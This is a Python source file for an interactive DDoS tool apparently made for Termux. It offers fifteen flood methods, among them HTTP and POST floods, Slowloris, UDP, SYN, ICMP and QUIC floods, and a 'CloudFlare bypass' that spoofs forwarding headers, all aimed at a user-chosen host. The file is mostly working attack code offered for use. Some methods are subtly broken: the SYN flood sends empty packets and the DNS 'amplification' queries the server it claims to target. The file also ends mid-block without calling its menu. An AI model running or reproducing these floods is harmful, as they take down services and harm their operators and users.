#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# DDoS Tools Termux - Created by Suika
# GitHub: https://github.com/suika-dev

import os
import sys
import time
import random
import socket
import threading
import requests
import subprocess
from concurrent.futures import ThreadPoolExecutor
import urllib3
import ssl
import json

# Disable SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Colors for terminal
class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    END = '\033[0m'

# Banner
def banner():
    os.system('clear')
    print(f"""{Colors.RED}{Colors.BOLD}
    ╔══════════════════════════════════════════════╗
    ║           🚀 DDoS TOOLS TERMUX 🚀            ║
    ║              Created by {Colors.CYAN}SUIKA{Colors.RED}                ║
    ║                                              ║
    ║    ███████╗██╗   ██╗██╗██╗  ██╗ █████╗      ║
    ║    ██╔════╝██║   ██║██║██║ ██╔╝██╔══██╗     ║
    ║    ███████╗██║   ██║██║█████╔╝ ███████║     ║
    ║    ╚════██║██║   ██║██║██╔═██╗ ██╔══██║     ║
    ║    ███████║╚██████╔╝██║██║  ██╗██║  ██║     ║
    ║    ╚══════╝ ╚═════╝ ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝     ║
    ║                                              ║
    ║      [ GitHub: https://github.com/suika-dev ]║
    ╚══════════════════════════════════════════════╝
    {Colors.END}""")

# User Agents
USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/119.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1',
    'Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36',
    'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)',
    'Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)',
    'SUIKA-DDOS-BOT/1.0 (Advanced Attack System)',
    'QUANTUM-DESTROYER/2.0 (Quantum Attack Vector)'
]

class DDoSAttack:
    def __init__(self):
        self.attack_running = False
        self.requests_sent = 0
        self.packets_sent = 0
        self.start_time = 0
        
    def print_status(self, attack_name, target):
        duration = time.time() - self.start_time
        rps = self.requests_sent / duration if duration > 0 else 0
        print(f"{Colors.GREEN}[{attack_name}] {Colors.CYAN}Target: {target} | Requests: {self.requests_sent} | RPS: {rps:.1f} | Duration: {duration:.1f}s{Colors.END}")

    # Method 1: HTTP Flood
    def http_flood(self, target, port=80, duration=60, threads=100):
        self.attack_running = True
        self.start_time = time.time()
        self.requests_sent = 0
        
        def attack():
            while self.attack_running and (time.time() - self.start_time) < duration:
                try:
                    headers = {
                        'User-Agent': random.choice(USER_AGENTS),
                        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                        'Accept-Language': 'en-US,en;q=0.5',
                        'Accept-Encoding': 'gzip, deflate',
                        'Connection': 'keep-alive',
                        'Cache-Control': 'no-cache'
                    }
                    
                    if port == 443:
                        url = f"https://{target}"
                    else:
                        url = f"http://{target}:{port}"
                    
                    response = requests.get(url, headers=headers, timeout=5, verify=False)
                    self.requests_sent += 1
                    
                except Exception as e:
                    self.requests_sent += 1
                    continue
        
        print(f"{Colors.YELLOW}[+] Starting HTTP Flood Attack on {target}:{port}{Colors.END}")
        print(f"{Colors.CYAN}[+] Using {threads} threads for {duration} seconds{Colors.END}")
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(attack) for _ in range(threads)]
            
            # Status updates
            while self.attack_running and (time.time() - self.start_time) < duration:
                self.print_status("HTTP-FLOOD", target)
                time.sleep(2)
            
            self.attack_running = False
            for future in futures:
                future.cancel()

    # Method 2: Slowloris Attack
    def slowloris(self, target, port=80, duration=60, sockets=200):
        self.attack_running = True
        self.start_time = time.time()
        self.requests_sent = 0
        
        def create_socket():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                s.connect((target, port))
                
                # Send incomplete HTTP request
                s.send(f"GET / HTTP/1.1\r\nHost: {target}\r\n".encode())
                s.send("User-Agent: {}\r\n".format(random.choice(USER_AGENTS)).encode())
                s.send("Content-Length: 1000000\r\n".encode())
                
                return s
            except:
                return None
        
        print(f"{Colors.YELLOW}[+] Starting Slowloris Attack on {target}:{port}{Colors.END}")
        print(f"{Colors.CYAN}[+] Creating {sockets} sockets for {duration} seconds{Colors.END}")
        
        socket_list = []
        
        # Create initial sockets
        for i in range(sockets):
            s = create_socket()
            if s:
                socket_list.append(s)
                self.requests_sent += 1
        
        # Maintain sockets
        start_time = time.time()
        while self.attack_running and (time.time() - start_time) < duration:
            for s in socket_list[:]:
                try:
                    # Send keep-alive headers
                    s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode())
                    self.requests_sent += 1
                except:
                    socket_list.remove(s)
                    new_socket = create_socket()
                    if new_socket:
                        socket_list.append(new_socket)
            
            # Refill sockets if some died
            while len(socket_list) < sockets:
                new_socket = create_socket()
                if new_socket:
                    socket_list.append(new_socket)
                    self.requests_sent += 1
            
            self.print_status("SLOWLORIS", target)
            time.sleep(10)
        
        # Cleanup
        for s in socket_list:
            try:
                s.close()
            except:
                pass
        
        self.attack_running = False

    # Method 3: UDP Flood
    def udp_flood(self, target, port=80, duration=60, threads=50):
        self.attack_running = True
        self.start_time = time.time()
        self.packets_sent = 0
        
        def send_udp():
            while self.attack_running and (time.time() - self.start_time) < duration:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    bytes = random._urandom(1024)
                    sock.sendto(bytes, (target, port))
                    self.packets_sent += 1
                    sock.close()
                except:
                    pass
        
        print(f"{Colors.YELLOW}[+] Starting UDP Flood Attack on {target}:{port}{Colors.END}")
        print(f"{Colors.CYAN}[+] Using {threads} threads for {duration} seconds{Colors.END}")
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(send_udp) for _ in range(threads)]
            
            while self.attack_running and (time.time() - self.start_time) < duration:
                duration_elapsed = time.time() - self.start_time
                pps = self.packets_sent / duration_elapsed if duration_elapsed > 0 else 0
                print(f"{Colors.GREEN}[UDP-FLOOD] {Colors.CYAN}Target: {target} | Packets: {self.packets_sent} | PPS: {pps:.1f} | Duration: {duration_elapsed:.1f}s{Colors.END}")
                time.sleep(2)
            
            self.attack_running = False
            for future in futures:
                future.cancel()

    # Method 4: TCP SYN Flood
    def syn_flood(self, target, port=80, duration=60, threads=100):
        self.attack_running = True
        self.start_time = time.time()
        self.packets_sent = 0
        
        def send_syn():
            while self.attack_running and (time.time() - self.start_time) < duration:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
                    s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
                    
                    # Create IP header
                    source_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
                    
                    # Send packet (simplified)
                    s.sendto(b'', (target, port))
                    self.packets_sent += 1
                    s.close()
                except:
                    # Fallback to regular sockets
                    try:
                        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        s.settimeout(1)
                        s.connect((target, port))
                        s.close()
                        self.packets_sent += 1
                    except:
                        pass
        
        print(f"{Colors.YELLOW}[+] Starting TCP SYN Flood Attack on {target}:{port}{Colors.END}")
        print(f"{Colors.CYAN}[+] Using {threads} threads for {duration} seconds{Colors.END}")
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(send_syn) for _ in range(threads)]
            
            while self.attack_running and (time.time() - self.start_time) < duration:
                duration_elapsed = time.time() - self.start_time
                pps = self.packets_sent / duration_elapsed if duration_elapsed > 0 else 0
                print(f"{Colors.GREEN}[SYN-FLOOD] {Colors.CYAN}Target: {target} | Packets: {self.packets_sent} | PPS: {pps:.1f} | Duration: {duration_elapsed:.1f}s{Colors.END}")
                time.sleep(2)
            
            self.attack_running = False
            for future in futures:
                future.cancel()

    # Method 5: POST Flood
    def post_flood(self, target, port=80, duration=60, threads=50):
        self.attack_running = True
        self.start_time = time.time()
        self.requests_sent = 0
        
        def attack():
            while self.attack_running and (time.time() - self.start_time) < duration:
                try:
                    headers = {
                        'User-Agent': random.choice(USER_AGENTS),
                        'Content-Type': 'application/x-www-form-urlencoded',
                        'Content-Length': '1000'
                    }
                    
                    data = 'x=' + 'a' * 900
                    
                    if port == 443:
                        url = f"https://{target}/"
                    else:
                        url = f"http://{target}:{port}/"
                    
                    response = requests.post(url, headers=headers, data=data, timeout=5, verify=False)
                    self.requests_sent += 1
                    
                except Exception as e:
                    self.requests_sent += 1
                    continue
        
        print(f"{Colors.YELLOW}[+] Starting POST Flood Attack on {target}:{port}{Colors.END}")
        print(f"{Colors.CYAN}[+] Using {threads} threads for {duration} seconds{Colors.END}")
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(attack) for _ in range(threads)]
            
            while self.attack_running and (time.time() - self.start_time) < duration:
                self.print_status("POST-FLOOD", target)
                time.sleep(2)
            
            self.attack_running = False
            for future in futures:
                future.cancel()

    # Method 6: ICMP Flood (Ping Flood)
    def icmp_flood(self, target, duration=60, threads=50):
        self.attack_running = True
        self.start_time = time.time()
        self.packets_sent = 0
        
        def send_ping():
            while self.attack_running and (time.time() - self.start_time) < duration:
                try:
                    # Using system ping command
                    subprocess.run(['ping', '-c', '1', '-W', '1', target], 
                                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                    self.packets_sent += 1
                except:
                    pass
        
        print(f"{Colors.YELLOW}[+] Starting ICMP Flood Attack on {target}{Colors.END}")
        print(f"{Colors.CYAN}[+] Using {threads} threads for {duration} seconds{Colors.END}")
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(send_ping) for _ in range(threads)]
            
            while self.attack_running and (time.time() - self.start_time) < duration:
                duration_elapsed = time.time() - self.start_time
                pps = self.packets_sent / duration_elapsed if duration_elapsed > 0 else 0
                print(f"{Colors.GREEN}[ICMP-FLOOD] {Colors.CYAN}Target: {target} | Packets: {self.packets_sent} | PPS: {pps:.1f} | Duration: {duration_elapsed:.1f}s{Colors.END}")
                time.sleep(2)
            
            self.attack_running = False
            for future in futures:
                future.cancel()

    # Method 7: DNS Amplification
    def dns_amplification(self, target, dns_server="8.8.8.8", duration=60, threads=30):
        self.attack_running = True
        self.start_time = time.time()
        self.packets_sent = 0
        
        def dns_query():
            while self.attack_running and (time.time() - self.start_time) < duration:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    
                    # Create DNS query (simplified)
                    query = b'\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x07example\x03com\x00\x00\x01\x00\x01'
                    sock.sendto(query, (dns_server, 53))
                    self.packets_sent += 1
                    sock.close()
                except:
                    pass
        
        print(f"{Colors.YELLOW}[+] Starting DNS Amplification Attack{Colors.END}")
        print(f"{Colors.CYAN}[+] Target DNS: {dns_server} | Using {threads} threads for {duration} seconds{Colors.END}")
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(dns_query) for _ in range(threads)]
            
            while self.attack_running and (time.time() - self.start_time) < duration:
                duration_elapsed = time.time() - self.start_time
                pps = self.packets_sent / duration_elapsed if duration_elapsed > 0 else 0
                print(f"{Colors.GREEN}[DNS-AMP] {Colors.CYAN}DNS Server: {dns_server} | Queries: {self.packets_sent} | QPS: {pps:.1f} | Duration: {duration_elapsed:.1f}s{Colors.END}")
                time.sleep(2)
            
            self.attack_running = False
            for future in futures:
                future.cancel()

    # Method 8: SSL/TLS Renegotiation
    def ssl_renegotiation(self, target, port=443, duration=60, threads=20):
        self.attack_running = True
        self.start_time = time.time()
        self.requests_sent = 0
        
        def ssl_attack():
            while self.attack_running and (time.time() - self.start_time) < duration:
                try:
                    context = ssl.create_default_context()
                    context.check_hostname = False
                    context.verify_mode = ssl.CERT_NONE
                    
                    with socket.create_connection((target, port), timeout=5) as sock:
                        with context.wrap_socket(sock, server_hostname=target) as ssock:
                            # Send request
                            ssock.send(b"GET / HTTP/1.1\r\nHost: " + target.encode() + b"\r\n\r\n")
                            ssock.recv(1024)
                            self.requests_sent += 1
                            
                except:
                    self.requests_sent += 1
                    continue
        
        print(f"{Colors.YELLOW}[+] Starting SSL Renegotiation Attack on {target}:{port}{Colors.END}")
        print(f"{Colors.CYAN}[+] Using {threads} threads for {duration} seconds{Colors.END}")
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(ssl_attack) for _ in range(threads)]
            
            while self.attack_running and (time.time() - self.start_time) < duration:
                self.print_status("SSL-REQ", target)
                time.sleep(2)
            
            self.attack_running = False
            for future in futures:
                future.cancel()

    # Method 9: Mixed Attack (Combination)
    def mixed_attack(self, target, port=80, duration=60, threads=100):
        self.attack_running = True
        self.start_time = time.time()
        self.requests_sent = 0
        
        def mixed_flood():
            while self.attack_running and (time.time() - self.start_time) < duration:
                attack_type = random.choice(['http', 'post', 'socket'])
                
                try:
                    if attack_type == 'http':
                        headers = {'User-Agent': random.choice(USER_AGENTS)}
                        if port == 443:
                            url = f"https://{target}"
                        else:
                            url = f"http://{target}:{port}"
                        requests.get(url, headers=headers, timeout=2, verify=False)
                        
                    elif attack_type == 'post':
                        headers = {
                            'User-Agent': random.choice(USER_AGENTS),
                            'Content-Type': 'application/x-www-form-urlencoded'
                        }
                        data = 'data=' + 'x' * 500
                        if port == 443:
                            url = f"https://{target}/"
                        else:
                            url = f"http://{target}:{port}/"
                        requests.post(url, headers=headers, data=data, timeout=2, verify=False)
                        
                    else:  # socket
                        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        s.settimeout(2)
                        s.connect((target, port))
                        s.send(b"GET / HTTP/1.1\r\n\r\n")
                        s.close()
                    
                    self.requests_sent += 1
                    
                except:
                    self.requests_sent += 1
                    continue
        
        print(f"{Colors.YELLOW}[+] Starting Mixed Flood Attack on {target}:{port}{Colors.END}")
        print(f"{Colors.CYAN}[+] Using {threads} threads for {duration} seconds{Colors.END}")
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(mixed_flood) for _ in range(threads)]
            
            while self.attack_running and (time.time() - self.start_time) < duration:
                self.print_status("MIXED-ATK", target)
                time.sleep(2)
            
            self.attack_running = False
            for future in futures:
                future.cancel()

    # Method 10: Random Data Flood
    def random_data_flood(self, target, port=80, duration=60, threads=50):
        self.attack_running = True
        self.start_time = time.time()
        self.packets_sent = 0
        
        def send_random():
            while self.attack_running and (time.time() - self.start_time) < duration:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(2)
                    s.connect((target, port))
                    
                    # Send random data
                    random_data = os.urandom(1024)
                    s.send(random_data)
                    self.packets_sent += 1
                    s.close()
                    
                except:
                    self.packets_sent += 1
                    continue
        
        print(f"{Colors.YELLOW}[+] Starting Random Data Flood on {target}:{port}{Colors.END}")
        print(f"{Colors.CYAN}[+] Using {threads} threads for {duration} seconds{Colors.END}")
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(send_random) for _ in range(threads)]
            
            while self.attack_running and (time.time() - self.start_time) < duration:
                duration_elapsed = time.time() - self.start_time
                pps = self.packets_sent / duration_elapsed if duration_elapsed > 0 else 0
                print(f"{Colors.GREEN}[RANDOM-DATA] {Colors.CYAN}Target: {target} | Packets: {self.packets_sent} | PPS: {pps:.1f} | Duration: {duration_elapsed:.1f}s{Colors.END}")
                time.sleep(2)
            
            self.attack_running = False
            for future in futures:
                future.cancel()

    # Method 11: WebSocket Flood
    def websocket_flood(self, target, port=80, duration=60, threads=30):
        self.attack_running = True
        self.start_time = time.time()
        self.requests_sent = 0
        
        def ws_attack():
            while self.attack_running and (time.time() - self.start_time) < duration:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(3)
                    s.connect((target, port))
                    
                    # WebSocket handshake
                    handshake = f"GET / HTTP/1.1\r\nHost: {target}\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nSec-WebSocket-Version: 13\r\n\r\n"
                    s.send(handshake.encode())
                    self.requests_sent += 1
                    s.close()
                    
                except:
                    self.requests_sent += 1
                    continue
        
        print(f"{Colors.YELLOW}[+] Starting WebSocket Flood on {target}:{port}{Colors.END}")
        print(f"{Colors.CYAN}[+] Using {threads} threads for {duration} seconds{Colors.END}")
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(ws_attack) for _ in range(threads)]
            
            while self.attack_running and (time.time() - self.start_time) < duration:
                self.print_status("WS-FLOOD", target)
                time.sleep(2)
            
            self.attack_running = False
            for future in futures:
                future.cancel()

    # Method 12: CloudFlare Bypass
    def cloudflare_bypass(self, target, duration=60, threads=80):
        self.attack_running = True
        self.start_time = time.time()
        self.requests_sent = 0
        
        def bypass_attack():
            while self.attack_running and (time.time() - self.start_time) < duration:
                try:
                    headers = {
                        'User-Agent': random.choice(USER_AGENTS),
                        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                        'Accept-Language': 'en-US,en;q=0.5',
                        'Accept-Encoding': 'gzip, deflate, br',
                        'DNT': '1',
                        'Connection': 'keep-alive',
                        'Upgrade-Insecure-Requests': '1',
                        'Sec-Fetch-Dest': 'document',
                        'Sec-Fetch-Mode': 'navigate',
                        'Sec-Fetch-Site': 'none',
                        'Cache-Control': 'max-age=0',
                        'TE': 'trailers'
                    }
                    
                    # Add CloudFlare bypass headers
                    headers['CF-Connecting-IP'] = f'{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}'
                    headers['X-Forwarded-For'] = f'{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}'
                    headers['X-Real-IP'] = f'{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}'
                    
                    response = requests.get(f"https://{target}", headers=headers, timeout=5, verify=False)
                    self.requests_sent += 1
                    
                except Exception as e:
                    self.requests_sent += 1
                    continue
        
        print(f"{Colors.YELLOW}[+] Starting CloudFlare Bypass Attack on {target}{Colors.END}")
        print(f"{Colors.CYAN}[+] Using {threads} threads for {duration} seconds{Colors.END}")
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(bypass_attack) for _ in range(threads)]
            
            while self.attack_running and (time.time() - self.start_time) < duration:
                self.print_status("CF-BYPASS", target)
                time.sleep(2)
            
            self.attack_running = False
            for future in futures:
                future.cancel()

    # Method 13: HTTP/2 Attack
    def http2_flood(self, target, port=443, duration=60, threads=40):
        self.attack_running = True
        self.start_time = time.time()
        self.requests_sent = 0
        
        def http2_attack():
            while self.attack_running and (time.time() - self.start_time) < duration:
                try:
                    # Using requests with HTTP/2 (if supported)
                    headers = {
                        'User-Agent': random.choice(USER_AGENTS),
                        'Accept': '*/*',
                        'Accept-Encoding': 'gzip, deflate, br',
                        'Connection': 'keep-alive',
                    }
                    
                    response = requests.get(f"https://{target}", headers=headers, timeout=5, verify=False)
                    self.requests_sent += 1
                    
                except:
                    self.requests_sent += 1
                    continue
        
        print(f"{Colors.YELLOW}[+] Starting HTTP/2 Flood Attack on {target}:{port}{Colors.END}")
        print(f"{Colors.CYAN}[+] Using {threads} threads for {duration} seconds{Colors.END}")
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(http2_attack) for _ in range(threads)]
            
            while self.attack_running and (time.time() - self.start_time) < duration:
                self.print_status("HTTP2-FLOOD", target)
                time.sleep(2)
            
            self.attack_running = False
            for future in futures:
                future.cancel()

    # Method 14: Resource Exhaustion
    def resource_exhaustion(self, target, port=80, duration=60, threads=100):
        self.attack_running = True
        self.start_time = time.time()
        self.requests_sent = 0
        
        def resource_attack():
            while self.attack_running and (time.time() - self.start_time) < duration:
                try:
                    # Open multiple connections and keep them alive
                    sockets = []
                    for _ in range(5):
                        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        s.settimeout(10)
                        s.connect((target, port))
                        s.send(b"GET / HTTP/1.1\r\nHost: " + target.encode() + b"\r\n" + b"X-a: " + os.urandom(10) + b"\r\n")
                        sockets.append(s)
                    
                    # Keep connections alive for a while
                    time.sleep(2)
                    
                    # Close connections
                    for s in sockets:
                        try:
                            s.close()
                        except:
                            pass
                    
                    self.requests_sent += len(sockets)
                    
                except:
                    self.requests_sent += 1
                    continue
        
        print(f"{Colors.YELLOW}[+] Starting Resource Exhaustion Attack on {target}:{port}{Colors.END}")
        print(f"{Colors.CYAN}[+] Using {threads} threads for {duration} seconds{Colors.END}")
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(resource_attack) for _ in range(threads)]
            
            while self.attack_running and (time.time() - self.start_time) < duration:
                self.print_status("RESOURCE-EX", target)
                time.sleep(2)
            
            self.attack_running = False
            for future in futures:
                future.cancel()

    # Method 15: QUIC Protocol Attack
    def quic_flood(self, target, port=443, duration=60, threads=30):
        self.attack_running = True
        self.start_time = time.time()
        self.requests_sent = 0
        
        def quic_attack():
            while self.attack_running and (time.time() - self.start_time) < duration:
                try:
                    # QUIC uses UDP, so we send UDP packets to QUIC port
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    
                    # Send random data to QUIC port (simulated QUIC handshake)
                    quic_like_data = os.urandom(1200)
                    sock.sendto(quic_like_data, (target, port))
                    self.requests_sent += 1
                    sock.close()
                    
                except:
                    self.requests_sent += 1
                    continue
        
        print(f"{Colors.YELLOW}[+] Starting QUIC Protocol Flood on {target}:{port}{Colors.END}")
        print(f"{Colors.CYAN}[+] Using {threads} threads for {duration} seconds{Colors.END}")
        
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(quic_attack) for _ in range(threads)]
            
            while self.attack_running and (time.time() - self.start_time) < duration:
                self.print_status("QUIC-FLOOD", target)
                time.sleep(2)
            
            self.attack_running = False
            for future in futures:
                future.cancel()

def main_menu():
    attack = DDoSAttack()
    
    while True:
        banner()
        print(f"\n{Colors.BOLD}{Colors.CYAN}╔══════════════════════════════════════════════╗{Colors.END}")
        print(f"{Colors.BOLD}{Colors.CYAN}║              SELECT ATTACK METHOD             ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.CYAN}╠══════════════════════════════════════════════╣{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  1.  HTTP Flood Attack                      ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  2.  Slowloris Attack                       ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  3.  UDP Flood Attack                       ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  4.  TCP SYN Flood Attack                   ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  5.  POST Flood Attack                      ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  6.  ICMP Flood (Ping) Attack               ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  7.  DNS Amplification Attack               ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  8.  SSL/TLS Renegotiation Attack           ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  9.  Mixed Flood Attack                     ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  10. Random Data Flood                      ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  11. WebSocket Flood Attack                 ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  12. CloudFlare Bypass Attack               ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  13. HTTP/2 Flood Attack                    ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  14. Resource Exhaustion Attack             ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.WHITE}║  15. QUIC Protocol Flood                    ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.CYAN}╠══════════════════════════════════════════════╣{Colors.END}")
        print(f"{Colors.BOLD}{Colors.RED}║  0.  Exit DDoS Tools                        ║{Colors.END}")
        print(f"{Colors.BOLD}{Colors.CYAN}╚══════════════════════════════════════════════╝{Colors.END}")
        
        choice = input(f"\n{Colors.YELLOW}[?] Select attack method (0-15): {Colors.END}")
        
        if choice == '0':
            print(f"{Colors.GREEN}[+] Thank you for using DDoS Tools by Suika!{Colors.END}")
            break
        
        elif choice in ['1', '2', '3', '4', '5', '8', '9', '10', '11', '13', '14', '15']:
            target = input(f"{Colors.YELLOW}[?] Enter target IP/hostname: {Colors.END}")
            port = int(input(f"{Colors.YELLOW}[?] Enter target port (default 80): {Colors.END}") or "80")
            duration = int(input(f"{Colors.YELLOW}[?] Enter attack duration in seconds (default 60): {Colors.END}") or "60")
            threads = int(input(f"{Colors.YELLOW}[?] Enter number of threads (default 50): {Colors.END}") or "50")
            
            try:
                if choice == '1':
                    attack.http_flood(target, port, duration, threads)
                elif choice == '2':
                    attack.slowloris(target, port, duration, threads)
                elif choice == '3':
                    attack.udp_flood(target, port, duration, threads)
                elif choice == '4':
                    attack.syn_flood(target, port, duration, threads)
                elif choice == '5':
                    attack.post_flood(target, port, duration, threads)
                elif choice == '8':
                    attack.ssl_renegotiation(target, port, duration, threads)
                elif choice == '9':
                    attack.mixed_attack(target, port, duration, threads)
                elif choice == '10':
                    attack.random_data_flood(target, port, duration, threads)
                elif choice == '11':
                    attack.websocket_flood(target, port, duration, threads)
                elif choice == '13':
                    attack.http2_flood(target, port, duration, threads)
                elif choice == '14':
                    attack.resource_exhaustion(target, port, duration, threads)
                elif choice == '15':
                    attack.quic_flood(target, port, duration, threads)
                
                input(f"\n{Colors.GREEN}[+] Attack completed! Press Enter to continue...{Colors.END}")
                
            except KeyboardInterrupt:
                print(f"\n{Colors.RED}[!] Attack stopped by user{Colors.END}")
                attack.attack_running = False
                time.sleep(2)
            except Exception as e:
                print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
                input(f"\n{Colors.RED}[!] Press Enter to continue...{Colors.END}")
        
        elif choice == '6':
            target = input(f"{Colors.YELLOW}[?] Enter target IP: {Colors.END}")
            duration = int(input(f"{Colors.YELLOW}[?] Enter attack duration in seconds (default 60): {Colors.END}") or "60")
            threads = int(input(f"{Colors.YELLOW}[?] Enter number of threads (default 50): {Colors.END}") or "50")
            
            try:
                attack.icmp_flood(target, duration, threads)
                input(f"\n{Colors.GREEN}[+] Attack completed! Press Enter to continue...{Colors.END}")
            except KeyboardInterrupt:
                print(f"\n{Colors.RED}[!] Attack stopped by user{Colors.END}")
                attack.attack_running = False
                time.sleep(2)
            except Exception as e:
                print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
                input(f"\n{Colors.RED}[!] Press Enter to continue...{Colors.END}")
        
        elif choice == '7':
            target = input(f"{Colors.YELLOW}[?] Enter DNS server IP (default 8.8.8.8): {Colors.END}") or "8.8.8.8"
            duration = int(input(f"{Colors.YELLOW}[?] Enter attack duration in seconds (default 60): {Colors.END}") or "60")
            threads = int(input(f"{Colors.YELLOW}[?] Enter number of threads (default 30): {Colors.END}") or "30")
            
            try:
                attack.dns_amplification(target, target, duration, threads)
                input(f"\n{Colors.GREEN}[+] Attack completed! Press Enter to continue...{Colors.END}")
            except KeyboardInterrupt:
                print(f"\n{Colors.RED}[!] Attack stopped by user{Colors.END}")
                attack.attack_running = False
                time.sleep(2)
            except Exception as e:
                print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
                input(f"\n{Colors.RED}[!] Press Enter to continue...{Colors.END}")
        
        elif choice == '12':
            target = input(f"{Colors.YELLOW}[?] Enter target domain (with CloudFlare): {Colors.END}")
            duration = int(input(f"{Colors.YELLOW}[?] Enter attack duration in seconds (default 60): {Colors.END}") or "60")
            threads = int(input(f"{Colors.YELLOW}[?] Enter number of threads (default 80): {Colors.END}") or "80")
            
            try:
                attack.cloudflare_bypass(target, duration, threads)
                input(f"\n{Colors.GREEN}[+] Attack completed! Press Enter to continue...{Colors.END}")
            except KeyboardInterrupt:
                print(f"\n{Colors.RED}[!] Attack stopped by user{Colors.END}")
                attack.attack_running = False
                time.sleep(2)
            except Exception as e:
                print(f"{Colors.RED}[!] Error: {e}{Colors.END}")
                input(f"\n{Colors.RED}[!] Press Enter to continue...{Colors.END}")
        
        else:
            print(f"{Colors.RED}[!] Invalid choice! Please select 0-15{Colors.END}")
            time.sleep(2)

if __name__ == "__main__":
    try:
        # Check if running on Termux
        if 'com.tex' not in os.environ.get('PREFIX', ''):
            print(f"{Colors.YELLOW}[!] Warning: This tool is optimized for Termux{Colors.END}")
        
        # Check dependencies
        try:
            import requests
        except ImportError:
            print(f"{Colors.RED}[!] Installing required packages...{Colors.END}")
            os.system('pip install requests urllib3')
            print(f"{Colors.GREEN}[+] Packages installed successfully!{Colors.END}")
